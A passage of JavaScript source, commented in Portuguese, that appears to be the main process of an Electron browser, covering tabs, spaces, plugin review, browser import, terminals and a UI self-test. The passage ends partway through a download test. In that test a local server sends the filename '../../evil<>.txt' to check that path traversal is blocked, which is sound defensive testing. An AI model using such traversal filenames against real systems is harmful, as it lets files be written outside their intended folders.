function abreAbaTerminal(view, { titulo, termId }) {
  const a = { id: proxId++, view, titulo, url: "terminal:" + titulo, favicon: "", faviconData: "", carregando: false, ultimoUso: Date.now(), dormindo: false, fixa: false, espaco, tipo: "terminal", termId };
  view.webContents.on("focus", () => { if (divisao?.ids.includes(a.id) && ativa !== a.id) { ativa = a.id; a.ultimoUso = Date.now(); estado(); } });   // na divisao de tela, clicar no terminal o torna a aba ativa
  abas.push(a); ativaAba(a.id); return a.id;
}
// Aba de PAINEL de plugin: pagina isolada do proprio plugin (sem rede, sem preload). Nunca dorme; fecha sozinha se o plugin for desligado, alterado ou removido.
function abreAbaPainel(view, { titulo, plugin, painel }) {
  const a = { id: proxId++, view, titulo, url: `painel:${plugin}/${painel}`, favicon: "", faviconData: "", carregando: false, ultimoUso: Date.now(), dormindo: false, fixa: false, espaco, tipo: "painel", plugin, painel };
  view.webContents.on("focus", () => { if (divisao?.ids.includes(a.id) && ativa !== a.id) { ativa = a.id; a.ultimoUso = Date.now(); estado(); } });
  abas.push(a); ativaAba(a.id); return a.id;
}
function fechaPaineisInvalidos() { if (plugins) for (const a of [...abas]) if (a.tipo === "painel" && !plugins.painelOk(a.plugin, a.painel)) fechaAba(a.id); }
function dormeAba(a) { desanexa(a.view); if (a.view && !a.view.webContents.isDestroyed()) a.view.webContents.close(); a.view = null; a.dormindo = true; if (divisao?.ids.includes(a.id)) divisao = null; }
function fechaAba(id) {
  const i = abas.findIndex(a => a.id === id);
  if (i < 0) return;
  const a = abas[i];
  const doEspaco = abas.filter(x => x.espaco === a.espaco && x.id !== id);
  if (a.tipo === "terminal") {   // fechar uma aba de terminal MATA o programa: se ainda esta vivo, pede para fechar de novo (como o Terminal do sistema pergunta)
    if (terminais.vivo(a.termId) && !(a.confirmaFechar && Date.now() - a.confirmaFechar < 3000)) { a.confirmaFechar = Date.now(); win?.webContents.send("plugin-mensagem", { plugin: "Terminal", texto: "o programa ainda está rodando: feche de novo em 3 segundos para encerrá-lo" }); return; }
    terminais.encerra(a.termId);
  }
  if (a.fixa) {   // fechar uma fixa so a poe para dormir (como no Arc); para tirar, desafixe
    dormeAba(a);
    const outra = doEspaco.filter(x => !x.dormindo).sort((x, y) => y.ultimoUso - x.ultimoUso)[0];
    if (ativa === id) { outra ? ativaAba(outra.id) : (ativa = null, novaAba()); } else estado();
    return;
  }
  if (divisao?.ids.includes(id)) divisao = null;   // fechar uma aba da divisao a desfaz
  abas.splice(i, 1);
  if (a.view) { desanexa(a.view); a.view.webContents.close(); }
  if (ativa === id) {
    const vizinha = doEspaco.find(x => abas.indexOf(x) >= i) || doEspaco.at(-1);   // a aba que ficou no lugar da fechada, ou a ultima
    ativa = null;
    vizinha ? ativaAba(vizinha.id) : novaAba();
  } else estado();
}
function fixaAba(id) { const a = abas.find(x => x.id === id); if (!a || !permitida(a.url) || a.url === "about:blank") return; a.fixa = !a.fixa; salva(); estado(); }
// Arrastar: `alvoId` = a aba antes da qual soltar (null = no fim do grupo); `fixar` true/false = soltou entre os favoritos / na lista.
function moveAba(id, alvoId, fixar) {
  const a = abas.find(x => x.id === id), alvo = alvoId == null ? null : abas.find(x => x.id === alvoId);
  if (!a || (alvoId != null && !alvo) || (alvo && (alvo.espaco !== a.espaco || alvo.id === a.id))) return;
  if (typeof fixar === "boolean" && fixar !== !!a.fixa) {
    if (fixar && (!permitida(a.url) || a.url === "about:blank")) return;   // mesma regra de fixar: so pagina de verdade
    a.fixa = fixar;
  }
  abas.splice(abas.indexOf(a), 1);
  let i;
  if (alvo) i = abas.indexOf(alvo);
  else { const grupo = abas.map((x, k) => [x, k]).filter(([x]) => x.espaco === a.espaco && !!x.fixa === !!a.fixa); i = grupo.length ? grupo.at(-1)[1] + 1 : abas.length; }
  abas.splice(i, 0, a);
  salva(); estado();
}
function vai(d) { const lista = abas.filter(a => a.espaco === espaco); const i = lista.findIndex(a => a.id === ativa); if (i >= 0) ativaAba(lista[(i + d + lista.length) % lista.length].id); }
function ativaEspaco(id) {
  if (!espacos.some(e => e.id === id)) return;
  const alvo = abas.filter(a => a.espaco === id).sort((x, y) => y.ultimoUso - x.ultimoUso)[0];
  espaco = id; salva();
  divisao = null;
  if (alvo) ativaAba(alvo.id); else { ativa = null; novaAba(); }
}
function vaiEspaco(d) { const i = espacos.findIndex(e => e.id === espaco); ativaEspaco(espacos[(i + d + espacos.length) % espacos.length].id); }
function criaEspaco(nome) {
  const n = String(nome || "").trim().slice(0, 40) || `Espaço ${espacos.length + 1}`;
  if (espacos.length >= 20) return;
  const id = Math.max(...espacos.map(e => e.id)) + 1;
  espacos.push({ id, nome: n, cor: CORES[espacos.length % CORES.length], fixas: [] });
  ativaEspaco(id);
}
function abrePaleta(modo) { win.webContents.send("paleta", modo); }

// ---------------------------------------------------------------- ponte com a interface (so estes comandos existem)
ipcMain.handle("pronto", () => { carregaConfig(); estado(); return { ajustes: cfg.ajustes, css: cssTotal(), plataforma: process.platform, tituloProprio: !MAC && barraPropria() }; });
ipcMain.on("area", (_e, r) => { area = { x: r.x, y: r.y, width: Math.max(0, r.width), height: Math.max(0, r.height) }; posiciona(); });
ipcMain.on("nova-aba", (_e, entrada) => novaAba(typeof entrada === "string" ? entrada : undefined));
ipcMain.on("fechar-aba", (_e, id) => fechaAba(id));
ipcMain.on("ativar-aba", (_e, id) => ativaAba(id));
ipcMain.on("mover-aba", (_e, id, alvoId, fixar) => { if (Number.isInteger(id) && (alvoId === null || Number.isInteger(alvoId))) moveAba(id, alvoId, typeof fixar === "boolean" ? fixar : null); });
ipcMain.on("fixar", (_e, id) => fixaAba(id));
ipcMain.on("espaco-ativar", (_e, id) => ativaEspaco(id));
ipcMain.on("espaco-criar", (_e, nome) => criaEspaco(nome));
ipcMain.handle("historico", (_e, q) => buscaHistorico([...hist.values()], String(q || "").slice(0, 200), 6));
ipcMain.on("historico-limpar", () => { hist.clear(); fs.rmSync(ARQ_HIST(), { force: true }); });
ipcMain.on("download-mostrar", (_e, id) => { const d = downloads.find(x => x.id === id); if (d && d.estado === "concluido") shell.showItemInFolder(d.caminho); });   // so um download que o proprio app criou
ipcMain.on("download-cancelar", (_e, id) => { const d = downloads.find(x => x.id === id); if (d && d.estado === "baixando") d.item.cancel(); });
ipcMain.on("busca-pagina", (_e, texto, direcao) => {   // busca dentro da pagina da aba ativa
  const wc = ativaWC(), t = String(texto || "").slice(0, 200);
  if (!wc) return;
  if (!t) return wc.stopFindInPage("clearSelection");
  wc.findInPage(t, { forward: direcao !== "tras", findNext: direcao === "frente" || direcao === "tras" });
});
ipcMain.on("busca-pagina-fim", () => ativaWC()?.stopFindInPage("clearSelection"));
ipcMain.on("permissao-responder", (_e, id, permitir, lembrar) => { if (pedidoAtual?.id === id) respondePedido(permitir === true, lembrar === true); });
ipcMain.handle("permissoes-site", () => { const o = origemDe(abaAtiva()?.url || ""); return { host: o ? new URL(o).host : "", n: o ? Object.keys(sitesPerm[o] || {}).length : 0 }; });
ipcMain.on("permissao-revogar", () => { const o = origemDe(abaAtiva()?.url || ""); if (o && sitesPerm[o]) { delete sitesPerm[o]; salvaPermissoes(); } });   // sempre o site da aba ativa: a interface nao escolhe qual
ipcMain.handle("marcadores", (_e, q) => {   // a pasta tambem entra na busca ("trabalho" acha o que esta na pasta Trabalho)
  const achados = buscaHistorico(marcadores.map(m => ({ url: m.url, titulo: `${m.titulo} ${m.pasta || ""}`, t: m.t })), String(q || "").slice(0, 200), 6);
  const porUrl = new Map(marcadores.map(m => [m.url, m]));
  return achados.map(a => ({ url: a.url, titulo: porUrl.get(a.url)?.titulo || "", pasta: porUrl.get(a.url)?.pasta || "" }));
});
// Importar de outro navegador: ler (uma COPIA) e mostrar primeiro; so aplica depois do "sim" da pessoa.
ipcMain.handle("importar-fontes", () => importador.fontes());
ipcMain.handle("importar-ler", async (_e, alvo) => { try { return { ok: true, revisao: importador.ler(typeof alvo === "object" && alvo ? { id: alvo.id, arquivo: alvo.arquivo } : { id: alvo }) }; } catch (e) { return { ok: false, erro: e.message }; } });
ipcMain.on("importar-descartar", (_e, id) => importador.descarta(Number(id)));
ipcMain.handle("importar-aplicar", (_e, id, escolha) => {
  const p = importador.consome(Number(id)); if (!p) return { ok: false, erro: "a revisão expirou: leia de novo" };
  const resultado = {};
  if (escolha?.marcadores === true && p.marcadores.length) { const r = fundeMarcadores(marcadores, p.marcadores); marcadores = r.lista; salvaMarcadores(); estado(); resultado.marcadores = { adicionados: r.adicionados, descartadosPorLimite: r.descartadosPorLimite }; }
  if (escolha?.historico === true && p.historico.length) {
    const tinha = new Set(hist.keys()), r = fundeHistorico(hist, p.historico); apara(hist); salvaHistorico();
    resultado.historico = { adicionados: [...hist.keys()].filter(u => !tinha.has(u)).length, atualizados: r.atualizados };   // conta so o que SOBROU depois do teto de 5000 (as paginas mais recentes)
  }
  return { ok: true, resultado };
});
ipcMain.on("marcador-alternar", () => alternaMarcador());
ipcMain.on("paleta", (_e, aberta) => { paleta = !!aberta; sincroniza(); });
ipcMain.on("dividir", (_e, id) => dividir(id));
ipcMain.on("sair-divisao", () => saiDivisao());
ipcMain.on("abrir", (_e, entrada, modo) => {
  const u = resolve(String(entrada), cfg.ajustes?.busca);
  if (!u) return;
  if (modo === "atual" && ativaWC()) ativaWC().loadURL(u);
  else if (modo === "dividir" && ativa !== null) { const antes = ativa, n = novaAba(u); ativa = antes; divisao = { ids: [antes, n.id] }; sincroniza(); estado(); }   // abre ao lado da atual
  else novaAba(u);
});
ipcMain.on("acao", (_e, nome) => { if (["recarregar", "voltar", "avancar", "inspecionar-interface"].includes(nome)) HANDLERS[nome](); });

// ---------------------------------------------------------------- dormir abas paradas
function dormeAbasParadas() {
  const min = cfg.ajustes?.dormir_apos_min;
  if (!min) return;
  let mudou = false;
  for (const a of abas) {
    if ((a.tipo || "pagina") !== "pagina" || a.id === ativa || divisao?.ids.includes(a.id) || a.dormindo || a.carregando || Date.now() - a.ultimoUso < min * 60000) continue;
    const wc = a.view.webContents;
    if (wc.isDestroyed() || wc.isCurrentlyAudible()) continue;   // nao dorme a que toca som
    dormeAba(a); mudou = true;
  }
  if (mudou) estado();
}
function arquivaAbasParadas() {   // abas soltas paradas ha `arquivar_apos_horas` saem da barra e vao para o arquivo (reabrir pela barra de comandos); nada e apagado
  const horas = cfg.ajustes?.arquivar_apos_horas;
  if (!horas) return;
  const v = AQ.escolheParaArquivar(abas, { agora: Date.now(), horas, ativa, divisao: divisao?.ids || [], tocando: a => { try { return !a.dormindo && a.view.webContents.isCurrentlyAudible(); } catch { return false; } } });
  if (!v.length) return;
  arquivo.guarda(v.map(a => ({ url: a.url, titulo: a.titulo, em: Date.now() })));   // grava ANTES de fechar: se falhar, a aba continua aberta
  for (const a of v) fechaAba(a.id);
}

// Lido do arquivo ANTES da janela existir (o titleBarStyle so vale na criacao). Qualquer problema = barra nativa, a opcao segura.
function barraPropria() {
  try { const a = JSON.parse(fs.readFileSync(path.join(CONFIG, "ajustes.json"), "utf8")); return !validaAjustes(a) && a.barra_de_titulo === "propria"; } catch { return false; }
}

// ---------------------------------------------------------------- partida
// Texto da revisao de um plugin (o mesmo que a pessoa ve no painel). Usado por `--revisar-plugin`, que NAO instala nada.
function textoRevisao(r) {
  const m = r.manifesto;
  return [`Plugin: ${m.nome} ${m.versao} (${m.id})${r.tipo === "atualizacao" ? "  [ATUALIZAÇÃO]" : r.tipo === "igual" ? "  [já instalado e idêntico]" : ""}`,
    m.descricao ? `  ${m.descricao}` : null, `Autor: ${m.autor || "(não informado)"}   Licença: ${m.licenca || "(não informada)"}`,
    `Origem: ${r.origem}`, `Commit: ${r.commit || "(pasta local, sem git)"}`, `Arquivos: ${r.arquivos.n}, ${Math.max(1, Math.round(r.arquivos.bytes / 1024))} KB (JS: ${Math.round(r.arquivos.js / 1024)} KB)`,
    `Permissões (a mais alta: ${r.nivel}):`, ...(r.permissoes.length ? r.permissoes.map(p => `  [${p.nivel.toUpperCase()}] ${p.nome}: ${p.texto}`) : ["  nenhuma"]),
    ...(r.diff ? [`Mudanças: +${r.diff.adicionados.length} arquivos, ~${r.diff.alterados.length} alterados, -${r.diff.removidos.length} removidos; permissões novas: ${r.diff.permissoesNovas.join(", ") || "nenhuma"}`] : []),
    ...(r.avisos.length ? ["Avisos: " + r.avisos.join("; ")] : []), "Nada foi instalado. Quem instala é a pessoa, pela barra de comandos (\"Instalar plugin…\"), depois de revisar."].filter(Boolean).join("\n");
}
const iImportar = process.argv.indexOf("--importar"), iRevisar = process.argv.indexOf("--revisar-plugin");
if (process.argv.includes("--probar-pty")) {   // `navegador --probar-pty`: prova que o terminal funciona NESTE sistema (roda no app empacotado e no CI)
  app.whenReady().then(async () => {
    const r = await require("./ptyboot.js").prova();
    console.log(`Terminal (node-pty) em ${process.platform}-${process.arch}, Electron ${process.versions.electron}:\n${r.linhas.join("\n")}\n${r.ok ? "OK" : "FALHOU"}`);
    app.exit(r.ok ? 0 : 1);
  });
} else if (iImportar >= 0) {   // `navegador --importar [chrome|firefox|edge|brave|<arquivo do Arc>]`: so MOSTRA o que acharia; nunca importa
  app.whenReady().then(() => {
    try {
      const imp = criaImportador({ TESTE }), arg = process.argv[iImportar + 1], lista = (!arg || arg.startsWith("--") || !path.isAbsolute(arg)) ? imp.fontes() : [];   // com um arquivo, nem lista as fontes
      if (!arg || arg.startsWith("--")) { console.log(lista.length ? "Fontes encontradas (nada foi lido):\n" + lista.map(f => `  - ${f.nome}`).join("\n") : "Nenhum navegador encontrado nos lugares de sempre."); return app.exit(0); }
      const alvo = path.isAbsolute(arg) ? { arquivo: arg } : { id: lista.find(f => f.nome.toLowerCase().includes(arg.toLowerCase()))?.id };
      if (!alvo.arquivo && !alvo.id) throw new Error(`não achei "${arg}" entre as fontes (rode sem argumento para ver a lista)`);
      const r = imp.ler(alvo);
      console.log([`Fonte: ${r.fonte.nome}`, `Favoritos: ${r.marcadores.n}${r.marcadores.amostra.length ? "  ex.: " + r.marcadores.amostra.join("; ") : ""}`, `Histórico: ${r.historico.n}${r.historico.amostra.length ? "  ex.: " + r.historico.amostra.join("; ") : ""}`,
        ...(r.avisos.length ? ["Avisos: " + r.avisos.join("; ")] : []), "Só uma cópia foi lida e NADA foi importado. Quem importa é a pessoa, pela barra de comandos (\"Importar de outro navegador…\")."].join("\n"));
      app.exit(0);
    } catch (e) { console.log("Falhou: " + e.message); app.exit(1); }
  });
} else if (iRevisar >= 0) {   // `navegador --revisar-plugin <pasta ou https do git>`: so mostra, nunca instala
  app.whenReady().then(async () => {
    try {
      const pl = criaPlugins({ CONFIG, TESTE, resolveUrl: () => null, acoes: {}, avisa() {}, mudou() {}, chave: () => chaveDeSelo(false) });   // so ler: nunca cria a chave
      pl.carregaTodos();
      const r = await pl.preparar(process.argv[iRevisar + 1] || "");
      console.log(textoRevisao(r)); pl.descarta(r.id); app.exit(0);
    } catch (e) { console.log("Recusado: " + e.message); app.exit(1); }
  });
} else if (CLONAR) {   // `navegador --clonar-interface`: sem janela
  app.whenReady().then(() => {
    try { semeia(); clonaInterface(); console.log(`Interface clonada em ${DIR_INTERFACE()}. Ela agora é sua e nunca é atualizada; edite à vontade (o navegador recarrega sozinho).`); app.exit(0); }
    catch (e) { console.log(e.message); app.exit(1); }
  });
} else if (CHECK) {   // `navegador --check`: confere a config sem abrir janela (codigo 0 = ok)
  app.whenReady().then(() => {
    if (!fs.existsSync(CONFIG)) { console.log(`Ainda não há configuração em ${CONFIG}: ela é criada com o padrão no primeiro início.`); return app.exit(0); }   // checar nunca escreve nada
    const erros = checaConfig(CONFIG);
    console.log(erros.length ? `Config com erro (${CONFIG}):\n` + erros.map(e => "  - " + e).join("\n") : `Config ok (${CONFIG})`);
    app.exit(erros.length ? 1 : 0);
  });
} else app.whenReady().then(() => {
  // A interface (padrao ou clone) nao tem rede: so arquivos locais e data:. As abas usam outras sessoes e nao passam por aqui.
  session.defaultSession.webRequest.onBeforeRequest((d, cb) => cb({ cancel: !requisicaoDaInterface(d.url, d.resourceType) }));
  semeia();
  escreveGuia();
  seguranca = criaSeguranca({ DADOS: app.getPath("userData"), chave: () => chaveDeSelo(true) });
  const automatico = () => !seguranca.pedir();
  plugins = criaPlugins({ CONFIG, TESTE, automatico, resolveUrl: u => /^https?:\/\//i.test(u) ? resolve(u) : null,
    acoes: { abaAtiva: () => { const a = abaAtiva(); return a ? { titulo: a.titulo, url: a.url } : null; }, abrir: u => novaAba(u), navegar: u => ativaWC()?.loadURL(u) },
    avisa: (plugin, texto) => win?.webContents.send("plugin-mensagem", { plugin, texto }), mudou: () => carregaConfig(), chave: () => chaveDeSelo(true), criaAbaPainel: (view, meta) => abreAbaPainel(view, meta) });
  plugins.carregaTodos(); plugins.reaprova();
  importador = criaImportador({ TESTE });
  agente = criaAgente({ CONFIG, DADOS: app.getPath("userData"), TESTE, chave: () => chaveDeSelo(true) });
  boosts = criaBoosts({ CONFIG, automatico, DADOS: app.getPath("userData"), chave: () => chaveDeSelo(true), paginas: () => abas.filter(a => (a.tipo || "pagina") === "pagina" && a.view && !a.view.webContents.isDestroyed()).map(a => a.view.webContents) });
  notas = criaNotas({ DADOS: app.getPath("userData") });
  arquivo = criaArquivo({ DADOS: app.getPath("userData"), abre: u => novaAba(u) });
  terminais = criaTerminais({ CONFIG, automatico, DADOS: app.getPath("userData"), TESTE, chave: () => chaveDeSelo(true), criaAba: (view, meta) => abreAbaTerminal(view, meta) });
  win = new BrowserWindow({ width: 1280, height: 820, minWidth: 720, minHeight: 440, title: "Navegador", backgroundColor: "#14141a",
    // macOS: sem barra de titulo, com os tres botoes sobre a barra lateral. Windows/Linux: barra nativa (a personalizada ainda nao foi testada la).
    ...(MAC ? { titleBarStyle: "hiddenInset", trafficLightPosition: { x: 16, y: 15 } }
      : barraPropria() ? { titleBarStyle: "hidden", titleBarOverlay: { color: "#14141a", symbolColor: "#f2f2f6", height: 36 } } : {}),   // Windows/Linux: so se a pessoa ligou (nao testado la)
    webPreferences: { preload: path.join(__dirname, "preload.js"), contextIsolation: true, nodeIntegration: false, sandbox: true, ...(TESTE || MEDIR ? { backgroundThrottling: false } : {}) } });
  if (!MAC) win.setMenuBarVisibility(false);   // sem barra de menu; os atalhos do teclas.json continuam valendo
  carregaInterface();
  win.webContents.on("will-navigate", e => e.preventDefault());                 // a interface nunca navega para fora
  win.webContents.setWindowOpenHandler(() => ({ action: "deny" }));
  win.webContents.once("did-finish-load", () => {
    podaFavicons();
    carregaEstado();
    carregaHistorico();
    carregaMarcadores();
    carregaPermissoes();
    const doEspaco = abas.filter(a => a.espaco === espaco);
    doEspaco.length ? ativaAba(doEspaco[0].id) : novaAba();
    vigia();
    setInterval(dormeAbasParadas, 5000); setInterval(arquivaAbasParadas, 60000);
    if (TESTE) autoteste();
    if (MEDIR) medir();
  });
  win.on("resize", posiciona);
  win.on("closed", () => { win = null; janelaFechada = true; });   // senao o vigia de arquivos e outros timers mexem num objeto destruido ("Object has been destroyed")
});
app.on("window-all-closed", () => app.quit());
let encerrando = false;
app.on("before-quit", e => {
  plugins?.limpaTudo();
  if (terminais && terminais.sessoes.size && !encerrando) { e.preventDefault(); encerrando = true; terminais.encerraTudo().finally(() => app.quit()); }   // mata os terminais e ESPERA: encerrar com um pty vivo derruba o processo
});

const espera = ms => new Promise(r => setTimeout(r, ms));
const js = c => win.webContents.executeJavaScript(c);
async function ate(cond, ms = 5000) { const t0 = Date.now(); while (Date.now() - t0 < ms) { try { if (await cond()) return true; } catch { /* tenta de novo */ } await espera(100); } return false; }   // espera a condicao (e nao um tempo fixo): UI real tem latencia variavel

// `npm run selftest`: usa a interface de verdade (clica, digita), confere o resultado e sai. Estado e config voltam ao que eram.
async function autoteste() {
  const sai = async (c, m) => { console.log(m); try { await terminais?.encerraTudo(); } catch { /* ja encerrados */ } app.exit(c); };
  const checks = [];
  const ok = (nome, cond, extra = "") => { checks.push(cond); console.log(`  ${cond ? "ok    " : "FALHOU"}  ${nome}${extra ? " (" + extra + ")" : ""}`); };
  const aj = path.join(CONFIG, "ajustes.json"), ajOrig = fs.readFileSync(aj, "utf8"), css = path.join(CONFIG, "estilo.css"), cssOrig = fs.readFileSync(css, "utf8");
  try {
    await espera(4000);
    seguranca.define(true);   // os testes de revisao/aprovacao abaixo rodam como a pessoa que LIGOU a trava; o modo automatico (padrao) tem bloco proprio no fim
    ok("abre com uma aba e o icone chega como data: (a interface nao busca nada)", abas.length === 1 && /^https?:/.test(abas[0].favicon || "") && (abas[0].faviconData || "").startsWith("data:image/") && (await js("document.querySelector('.aba img.favicon, .fav img.favicon')?.src.startsWith('data:image/') === true")), (abas[0]?.favicon || "").slice(0, 40));
    ok("layout arc: pagina ao lado da barra lateral", abaAtiva().view.getBounds().x > 200, `x=${abaAtiva().view.getBounds().x}`);

    await js("document.querySelector('#pill').click()");   // abre a barra de comandos clicando
    await espera(400);
    ok("barra de comandos abre e esconde a pagina", (await js("!document.querySelector('#paleta').hidden")) && !win.contentView.children.includes(abaAtiva().view));
    const digita = t => js(`(() => { const q = document.querySelector('#paleta-q'); q.value = ${JSON.stringify(t)}; q.dispatchEvent(new Event('input')); q.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true })); })()`);
    await digita("example.com");   // clicar no endereco = "ir para": navega a aba atual
    await espera(3500);
    ok("endereco: Enter navega a aba atual e a pagina volta", abas.length === 1 && abaAtiva().url.startsWith("https://example.com") && win.contentView.children.includes(abaAtiva().view) && (await js("document.querySelector('#paleta').hidden")));
    await js("document.querySelector('.nova-aba-linha').click()"); await espera(400);   // "+ Nova aba" = abrir em aba nova
    await digita("example.org");
    await espera(3500);
    ok("nova aba: Enter abre aba nova", abas.length === 2 && abaAtiva().url.startsWith("https://example.org"));

    const achou = await js("nav.historico('example')");
    ok("historico: lembra o que voce visitou e acha pela barra de comandos", achou.length >= 2 && achou.some(h => h.url.includes("example.com")) && fs.readFileSync(ARQ_HIST(), "utf8").includes("example.org"), `${achou.length} achados`);
    await js("nav.limparHistorico()"); await espera(300);
    ok("historico: limpar apaga memoria e arquivo", (await js("nav.historico('')")).length === 0 && !fs.existsSync(ARQ_HIST()));

    await js(`nav.fixar(${ativa})`); await espera(900);
    const salvo = JSON.parse(fs.readFileSync(ARQ_ESTADO(), "utf8"));
    ok("fixar grava no estado", salvo.espacos[0].fixas.length === 1 && salvo.espacos[0].fixas[0].url.startsWith("https://example.org"));
    ok("estado salvo e valido para reabrir, com versao", limpaEstado(salvo)?.espacos[0].fixas.length === 1 && salvo.versao === ESTADO_VERSAO);

    await js("nav.criarEspaco('Trabalho')"); await espera(3000);
    ok("novo espaco tem a propria aba", espacos.length === 2 && abaAtiva().espaco === espacos[1].id && abas.filter(a => a.espaco === espaco).length === 1);

    await session.fromPartition(`persist:espaco-${espacos[1].id}`).cookies.set({ url: "https://example.com", name: "t", value: "1" });
    const noOutro = await session.fromPartition(`persist:espaco-${espacos[0].id}`).cookies.get({ name: "t" });
    ok("sessao por espaco: cookie de um espaco nao aparece no outro", noOutro.length === 0 && (await abaAtiva().view.webContents.session.cookies.get({ name: "t" })).length === 1);

    // ---- reordenar abas arrastando (eventos de arrastar reais, disparados na interface)
    const t1 = novaAba("example.com"), t2 = novaAba("example.org"), t3 = novaAba("example.net");
    await espera(500);
    const ordem = () => abas.filter(a => a.espaco === espaco && !a.fixa).map(a => a.id);
    const dnd = (tipo, sel) => js(`(() => { const e = document.querySelector(${JSON.stringify(sel)}); e.dispatchEvent(new DragEvent(${JSON.stringify(tipo)}, { bubbles: true, cancelable: true, dataTransfer: new DataTransfer() })); })()`);
    const arrasta = async (idOrigem, selAlvo) => { await dnd("dragstart", `.aba[data-id="${idOrigem}"]`); await dnd("dragover", selAlvo); await dnd("drop", selAlvo); await dnd("dragend", `.aba[data-id="${idOrigem}"]`).catch(() => {}); await espera(300); };
    const antes = ordem();
    await arrasta(t3.id, `.aba[data-id="${t1.id}"]`);
    const depois = ordem();
    ok("arrastar: soltar sobre uma aba a coloca antes dela", depois.indexOf(t3.id) === depois.indexOf(t1.id) - 1 && depois.length === antes.length, `${antes.length} abas`);
    await dnd("dragstart", `.aba[data-id="${t2.id}"]`); await dnd("dragover", "#favoritos"); await dnd("drop", "#favoritos"); await espera(400);
    ok("arrastar: soltar na area dos favoritos fixa a aba", t2.fixa === true && JSON.parse(fs.readFileSync(ARQ_ESTADO(), "utf8")).espacos.find(e => e.id === espaco).fixas.some(f => f.url.includes("example.org")));
    await dnd("dragstart", `.fav[data-id="${t2.id}"]`); await dnd("dragover", `.aba[data-id="${t1.id}"]`); await dnd("drop", `.aba[data-id="${t1.id}"]`); await espera(400);
    ok("arrastar: soltar um favorito na lista o desafixa, antes da aba alvo", t2.fixa === false && ordem().indexOf(t2.id) === ordem().indexOf(t1.id) - 1);
    ok("arrastar: o corpo nao fica preso no modo de arrasto", await js("!document.body.classList.contains('arrastando')"));
    for (const t of [t1, t2, t3]) fechaAba(t.id);
    await espera(300);

    // ---- marcadores: estrela, persistencia e busca
    const tm = novaAba("example.com"); await espera(800);
    await js("document.querySelector('#estrela').click()"); await espera(400);
    const arqMarc = () => JSON.parse(fs.readFileSync(ARQ_MARC(), "utf8"));
    ok("marcadores: a estrela marca a pagina e grava no arquivo", marcados.has(tm.url) && arqMarc().itens.some(m => m.url === tm.url) && (await js("document.querySelector('#estrela').classList.contains('marcado')")));
    ok("marcadores: aparecem na busca da barra de comandos", (await js("nav.marcadores('example')")).some(m => m.url === tm.url));
    HANDLERS["marcar-pagina"](); await espera(400);
    ok("marcadores: marcar de novo desmarca (tambem pela tecla)", !marcados.has(tm.url) && arqMarc().itens.length === 0 && !(await js("document.querySelector('#estrela').classList.contains('marcado')")));
    fechaAba(tm.id); await espera(300);

    // ---- permissoes de sites: pedido na lateral, negar, permitir e lembrar, revogar
    const srv3 = require("node:http").createServer((_q, r) => { r.writeHead(200, { "content-type": "text/html" }); r.end("<p>oi</p>"); });
    await new Promise(r => srv3.listen(0, "127.0.0.1", r));
    const abaPerm = novaAba(`http://127.0.0.1:${srv3.address().port}/`);
    await ate(() => !abaPerm.carregando, 5000); await espera(500);
    const wcp = abaPerm.view.webContents, pede = () => wcp.executeJavaScript("Notification.requestPermission()");
    const pedidoVisivel = () => js("!document.querySelector('#permissao').hidden");
    const responde = (botao, lembrar) => js(`document.querySelector('#permissao-lembrar').checked = ${lembrar}; document.querySelector('${botao}').click()`);
    let p = pede(); const apareceu = await ate(pedidoVisivel, 4000), texto = await js("document.querySelector('#permissao-texto').textContent");
    await responde("#permissao-nao", false);
    ok("permissoes: o pedido aparece na lateral e Negar devolve denied", apareceu && /127\.0\.0\.1.*notifica/.test(texto) && (await p) === "denied", `${texto} -> ${await p}`);
    p = pede(); await ate(pedidoVisivel, 4000); await responde("#permissao-ok", true);
    ok("permissoes: Permitir + lembrar devolve granted e grava por site", (await p) === "granted" && sitesPerm[Object.keys(sitesPerm)[0]]?.notifications === "allow" && fs.existsSync(ARQ_PERM()));
    const de = Date.now(), r3 = await pede();
    ok("permissoes: decisao lembrada nao pergunta de novo", r3 === "granted" && !(await pedidoVisivel()) && Date.now() - de < 2000);
    ativaAba(abaPerm.id); await js("nav.revogarPermissoes()"); await espera(300);
    p = pede(); const voltou = await ate(pedidoVisivel, 4000); await responde("#permissao-nao", false); await p;
    ok("permissoes: revogar faz o site voltar a perguntar", voltou && !Object.keys(sitesPerm).length);
    srv3.close(); fechaAba(abaPerm.id); await espera(300);

    // ---- barra de titulo propria (Windows/Linux): aqui so o LAYOUT e conferido, simulando a classe; os botoes reais do sistema nao existem no macOS
    const yEstavel = async () => { let anterior = -1, iguais = 0; for (let n = 0; n < 40 && iguais < 3; n++) { const y = abaAtiva().view.getBounds().y; iguais = y === anterior ? iguais + 1 : 0; anterior = y; await espera(100); } return anterior; };   // espera a medida parar de mudar
    const yAntes = await yEstavel();
    await js("document.body.classList.add('titulo-proprio')");
    const y1 = await ate(() => abaAtiva().view.getBounds().y >= yAntes + 36, 8000);
    await js("document.body.classList.remove('titulo-proprio')");
    ok("barra de titulo propria: a pagina desce 36px e volta (layout; botoes reais so em Windows/Linux)", y1 && await ate(() => abaAtiva().view.getBounds().y === yAntes, 8000), `${yAntes} -> +36`);

    // ---- tema claro: a interface E os sites passam a ver prefers-color-scheme: light
    fs.writeFileSync(aj, ajOrig.replace('"tema": "escuro"', '"tema": "claro"'));
    const veClaro = async () => (await js("matchMedia('(prefers-color-scheme: light)').matches")) && (await js("getComputedStyle(document.documentElement).getPropertyValue('--fundo').trim()")) === "#f3f3f8";
    ok("tema claro: a interface troca as cores", await ate(veClaro), String(nativeTheme.themeSource));
    ok("tema claro: os sites tambem veem prefers-color-scheme: light", await abaAtiva().view.webContents.executeJavaScript("matchMedia('(prefers-color-scheme: light)').matches"));
    fs.writeFileSync(aj, ajOrig);
    ok("tema escuro volta ao reverter", await ate(async () => (await js("matchMedia('(prefers-color-scheme: dark)').matches")) && (await js("getComputedStyle(document.documentElement).getPropertyValue('--fundo').trim()")) === "#101015"));

    // ---- download de verdade, de um servidor local que tenta sair da pasta e usar caracteres proibidos no nome
    const srv = require("node:http").createServer((_q, r) => { r.writeHead(200, { "content-type": "application/octet-stream", "content-disposition": 'attachment; filename="../../evil<>.txt"' }); r.end("ola"); });
    await new Promise(r => srv.listen(0, "127.0.0.1", r));
    const abaDl = novaAba(`http://127.0.0.1:${srv.address().port}/a`);
    const baixou = await ate(() => downloads[0]?.estado === "concluido", 8000);
    const dlDir = app.getPath("downloads"), dl = downloads[0];
